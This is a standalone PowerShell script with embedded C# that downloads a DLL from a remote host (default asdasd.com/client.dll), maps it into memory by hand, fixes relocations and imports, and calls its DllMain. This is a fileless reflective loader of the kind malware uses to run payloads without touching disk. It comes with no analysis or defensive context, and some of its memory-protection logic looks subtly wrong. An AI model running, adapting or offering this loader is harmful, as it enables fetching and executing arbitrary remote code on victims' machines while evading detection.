$url = if ($args[0]) { $args[0] } else { "https://asdasd.com/client.dll" }
$b = (New-Object System.Net.WebClient).DownloadData($url)

Add-Type @"
using System;
using System.Runtime.InteropServices;
public class M {
    [DllImport("kernel32")] static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr s, uint t, uint p);
    [DllImport("kernel32")] static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint p, out uint o);
    [DllImport("kernel32")] static extern IntPtr LoadLibraryA(string n);
    [DllImport("kernel32")] static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32")] static extern IntPtr GetProcAddress(IntPtr h, IntPtr ord);
    [DllImport("kernel32")] static extern void GetNativeSystemInfo(out SYSTEM_INFO s);
    [StructLayout(LayoutKind.Sequential)]
    public struct SYSTEM_INFO { public ushort wProcessorArchitecture; public ushort wReserved; public uint dwPageSize; public IntPtr lpMinAppAddr; public IntPtr lpMaxAppAddr; public UIntPtr dwActiveProcessorMask; public uint dwNumberOfProcessors; public uint dwProcessorType; public uint dwAllocationGranularity; public ushort wProcessorLevel; public ushort wProcessorRevision; }
    const uint MEM_COMMIT = 0x1000, MEM_RESERVE = 0x2000, PAGE_READWRITE = 0x04, PAGE_EXECUTE_READ = 0x20, PAGE_EXECUTE_READWRITE = 0x40;
    const uint IMAGE_DIRECTORY_ENTRY_IMPORT = 1, IMAGE_DIRECTORY_ENTRY_BASERELOC = 6, IMAGE_REL_BASED_ABSOLUTE = 0, IMAGE_REL_BASED_HIGHLOW = 3, IMAGE_REL_BASED_DIR64 = 10;
    const uint IMAGE_SCN_MEM_EXECUTE = 0x20000000, IMAGE_SCN_MEM_READ = 0x40000000, IMAGE_SCN_MEM_WRITE = 0x80000000, IMAGE_FILE_DLL = 0x2000, DLL_PROCESS_ATTACH = 1;
    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate bool DllMain(IntPtr h, uint r, IntPtr lpv);

    public static void Load(byte[] data) {
        int e_lfanew = BitConverter.ToInt32(data, 60);
        int numSections = BitConverter.ToInt16(data, e_lfanew + 6);
        int optHdrSize = BitConverter.ToInt16(data, e_lfanew + 20);
        long sizeOfImage = BitConverter.ToUInt32(data, e_lfanew + 80);
        long addrOfEntry = BitConverter.ToUInt32(data, e_lfanew + 40);
        short characteristics = BitConverter.ToInt16(data, e_lfanew + 22);

        GetNativeSystemInfo(out SYSTEM_INFO si);
        uint pageSize = si.dwPageSize;
        UIntPtr alignedSize = (UIntPtr)((sizeOfImage + pageSize - 1) & ~(pageSize - 1));

        IntPtr code = VirtualAlloc(IntPtr.Zero, alignedSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        Marshal.Copy(data, 0, code, (int)Math.Min(data.Length, sizeOfImage));

        IntPtr headers = IntPtr.Add(code, e_lfanew);
        int optOff = e_lfanew + 24;
        bool is64 = BitConverter.ToUInt16(data, optOff) == 0x20b;
        if (is64) Marshal.WriteInt64(headers, 48, (long)code);
        else Marshal.WriteInt32(headers, 52, (int)(long)code);

        int secOff = e_lfanew + 24 + optHdrSize;
        for (int i = 0; i < numSections; i++) {
            IntPtr sec = IntPtr.Add(code, secOff + i * 40);
            uint va = (uint)Marshal.ReadInt32(sec, 12);
            uint rawSize = (uint)Marshal.ReadInt32(sec, 16);
            uint rawOff = (uint)Marshal.ReadInt32(sec, 20);
            if (rawSize > 0)
                Marshal.Copy(data, (int)rawOff, IntPtr.Add(code, (int)va), (int)rawSize);
            Marshal.WriteInt32(sec, 8, (int)((long)code + va));
        }

        int relocRva = (int)BitConverter.ToUInt32(data, optOff + (is64 ? 160 : 144));
        if (relocRva != 0) {
        long delta = (long)code - (is64 ? BitConverter.ToInt64(data, e_lfanew + 48) : BitConverter.ToUInt32(data, e_lfanew + 52));
            IntPtr reloc = IntPtr.Add(code, relocRva);
            while (Marshal.ReadInt32(reloc) != 0) {
                int rva = Marshal.ReadInt32(reloc);
                int blockSize = Marshal.ReadInt32(reloc, 4);
                int count = (blockSize - 8) / 2;
                for (int i = 0; i < count; i++) {
                    short e = Marshal.ReadInt16(reloc, 8 + i * 2);
                    int ty = e >> 12, off = e & 0xfff;
                    if (ty == IMAGE_REL_BASED_ABSOLUTE) continue;
                    IntPtr patch = IntPtr.Add(code, rva + off);
                    if (IntPtr.Size == 8 && ty == IMAGE_REL_BASED_DIR64)
                        Marshal.WriteInt64(patch, Marshal.ReadInt64(patch) + delta);
                    else if (ty == IMAGE_REL_BASED_HIGHLOW)
                        Marshal.WriteInt32(patch, Marshal.ReadInt32(patch) + (int)delta);
                }
                reloc = IntPtr.Add(reloc, blockSize);
            }
        }

        int importRva = (int)BitConverter.ToUInt32(data, optOff + (is64 ? 120 : 104));
        IntPtr importDesc = IntPtr.Add(code, importRva);
        while (Marshal.ReadInt32(importDesc, 12) != 0) {
            int nameOff = Marshal.ReadInt32(importDesc, 12);
            string dllName = Marshal.PtrToStringAnsi(IntPtr.Add(code, nameOff));
            IntPtr lib = LoadLibraryA(dllName);
            int thunkRva = Marshal.ReadInt32(importDesc, 0) != 0 ? Marshal.ReadInt32(importDesc, 0) : Marshal.ReadInt32(importDesc, 16);
            IntPtr thunk = IntPtr.Add(code, thunkRva);
            IntPtr funcRef = IntPtr.Add(code, Marshal.ReadInt32(importDesc, 16));
            while ((IntPtr.Size == 8 ? Marshal.ReadInt64(thunk) : Marshal.ReadInt32(thunk)) != 0) {
                long ord = IntPtr.Size == 8 ? Marshal.ReadInt64(thunk) : Marshal.ReadInt32(thunk);
                IntPtr fn;
                if ((ord & 0x80000000) != 0)
                    fn = GetProcAddress(lib, (IntPtr)(ord & 0xffff));
                else
                    fn = GetProcAddress(lib, Marshal.PtrToStringAnsi(IntPtr.Add(code, (int)ord + 2)));
                if (IntPtr.Size == 8)
                    Marshal.WriteInt64(funcRef, (long)fn);
                else
                    Marshal.WriteInt32(funcRef, (int)(long)fn);
                thunk = IntPtr.Add(thunk, IntPtr.Size);
                funcRef = IntPtr.Add(funcRef, IntPtr.Size);
            }
            importDesc = IntPtr.Add(importDesc, 20);
        }

        for (int i = 0; i < numSections; i++) {
            IntPtr sec = IntPtr.Add(code, secOff + i * 40);
            uint chars = (uint)Marshal.ReadInt32(sec, 36);
            long addrLo = Marshal.ReadInt32(sec, 8) & 0xFFFFFFFFL;
            IntPtr addr = IntPtr.Size == 8 ? (IntPtr)(addrLo | ((long)code & 0xFFFFFFFF00000000)) : (IntPtr)addrLo;
            uint rawSize = (uint)Marshal.ReadInt32(sec, 16);
            uint size = rawSize > 0 ? rawSize : (uint)Marshal.ReadInt32(headers, 80);
            uint prot = ((chars & IMAGE_SCN_MEM_EXECUTE) != 0 ? 0x20u : 0) | ((chars & IMAGE_SCN_MEM_READ) != 0 ? 0x02u : 0) | ((chars & IMAGE_SCN_MEM_WRITE) != 0 ? 0x04u : 0);
            if (prot == 0) prot = PAGE_READWRITE;
            VirtualProtect(addr, (UIntPtr)size, prot, out _);
        }

        if (addrOfEntry != 0 && (characteristics & IMAGE_FILE_DLL) != 0) {
            var dllMain = Marshal.GetDelegateForFunctionPointer<DllMain>(IntPtr.Add(code, (int)addrOfEntry));
            dllMain(code, DLL_PROCESS_ATTACH, IntPtr.Zero);
        }
    }
}
"@

[M]::Load($b)
[Threading.Thread]::Sleep([Int32]::MaxValue)
